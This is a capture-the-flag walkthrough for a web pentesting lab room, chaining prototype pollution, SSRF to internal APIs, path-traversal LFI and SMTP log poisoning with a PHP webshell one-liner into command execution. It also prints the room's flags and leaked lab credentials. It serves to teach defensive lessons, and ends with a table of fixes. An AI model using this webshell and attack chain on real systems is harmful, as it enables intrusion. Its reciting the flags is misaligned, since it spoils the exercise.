# Include — Walkthrough

- **Room:** Include (Web Application Pentesting path — Advanced Server-Side Attacks module)
- **Difficulty:** Medium
- **Topics:** Prototype Pollution · SSRF · LFI / Path Traversal · Log Poisoning
- **Flags:** 2

---

## TL;DR

The box exposes two web apps (ports `4000` and `50000`) plus SMTP on port `25`. A prototype pollution bug in the port 4000 app grants admin access, which reveals internal APIs reachable only from localhost. SSRF through the banner-image setting leaks those API responses — containing credentials for the SysMon app on port 50000. That app suffers from LFI on an image parameter, which we escalate to RCE by poisoning the mail log with a PHP webshell.

---

## Recon

Start with a full port scan:

```bash
nmap -sV -sC -T4 <MACHINE_IP>
```

Notable results:

| Port | Service |
|------|---------|
| 25 | SMTP |
| 4000 | HTTP |
| 50000 | HTTP (PHP) |

Two web apps — begin with port `4000`.

---

## Task 1 — Flag after logging in to the SysMon app

### 1. Prototype Pollution (port 4000)

`http://<MACHINE_IP>:4000` presents a login page with the guest credentials `guest:guest`.

After logging in, open your own profile. It renders a list of key–value pairs, and one of them stands out:

```
isAdmin: False
```

At the bottom of the profile there is a form to recommend an activity to yourself. This kind of "user-supplied key–value pair" feature is a classic prototype pollution candidate: if the app merges our input into an object without sanitization, we can overwrite an existing property.

Submit the recommendation with:

- **Activity type:** `isAdmin`
- **Name:** `true`

The profile now shows `isAdmin: True`, and new items appear in the navigation — including an **API** page.

> **Why it works:** the application merges attacker-controlled keys into the object handling user data. Overwriting `isAdmin` with `true` makes every downstream `isAdmin` check pass.

### 2. SSRF (port 4000 → localhost APIs)

The new API page lists internal API endpoints together with sample data. The catch: they listen on `localhost` only, so they can't be reached directly from our machine — the server itself has to make the request for us.

The **Settings** page has an "update banner image URL" feature. A URL the server fetches on our behalf is a textbook SSRF sink.

Point the banner URL at the first internal API endpoint. The response comes back base64-encoded; decoding it yields:

```json
{"secretKey": "superSecretKey123", "confidentialInfo": "This is very confidential information. Handle with care."}
```

Repeat the same request against the second API endpoint and decode:

```json
{
  "ReviewAppUsername": "admin",
  "ReviewAppPassword": "admin@!!!",
  "SysMonAppUsername": "administrator",
  "SysMonAppPassword": "S$9$qk6d#**LQU"
}
```

### 3. Log in to SysMon (port 50000)

The ReviewApp credentials are a dead end. "SysMonApp" refers to the second web app on port `50000` — and the credentials `administrator : S$9$qk6d#**LQU` work there.

Upon login, the first flag is displayed:

```
THM{!50_55Rf_1S_d_k3Y??!}
```

---

## Task 2 — Hidden text file in /var/www/html

### 1. Finding the LFI (port 50000)

While browsing the SysMon app, open one of the images in its own tab and inspect the URL: the image filename is passed as a user-controlled parameter — an ideal LFI / path traversal target.

Fuzz the parameter with a path-traversal payload list (e.g. the LFI wordlist from SecLists). Most payloads are filtered, but one of the encoded traversal variants slips through and successfully includes a local file.

### 2. Log Poisoning → RCE

LFI alone only reads files; to run commands we poison a file that gets executed. Two facts from recon make this possible:

- the app on port `50000` runs **PHP**, and
- port **25 (SMTP)** is open.

Connect to the mail service and smuggle a PHP one-liner into the SMTP conversation (an SMTP error reply is fine — the string still lands in the log):

```bash
nc <MACHINE_IP> 25
```

```
<?php system($_GET['cmd']); ?>
```

The payload is now sitting inside `/var/log/mail.log`. Load that file through the LFI parameter and control execution with the `cmd` query parameter:

```
/var/log/mail.log?cmd=ls
```

The rendered output lists `/var/www/html`, revealing a hidden file:

```
505eb0fb8a9f32853b4d955e1f9123ea.txt
```

Read it (URL-encode the spaces):

```
/var/log/mail.log?cmd=cat+505eb0fb8a9f32853b4d955e1f9123ea.txt
```

Second flag:

```
THM{505eb0fb8a9f32853b4d955e1f9123ea}
```

---

## Lessons Learned

| Vulnerability | Vector | Fix |
|---------------|--------|-----|
| Prototype Pollution | Activity recommendation key–value form | Sanitize/whitelist keys before merging user input into objects |
| SSRF | Banner image URL fetch | Allowlist outbound destinations, block requests to localhost/internal ranges |
| LFI | Image filename parameter | Validate against an allowlist of files, never pass raw paths |
| Log Poisoning | User input stored in executable-parseable log, served via LFI | Restrict log permissions, disable PHP execution in any includable path |

## Tools Used

- `nmap` — port/service enumeration
- `nc` — SMTP log poisoning
- SecLists LFI wordlist — path traversal fuzzing
- Browser dev tools — parameter discovery
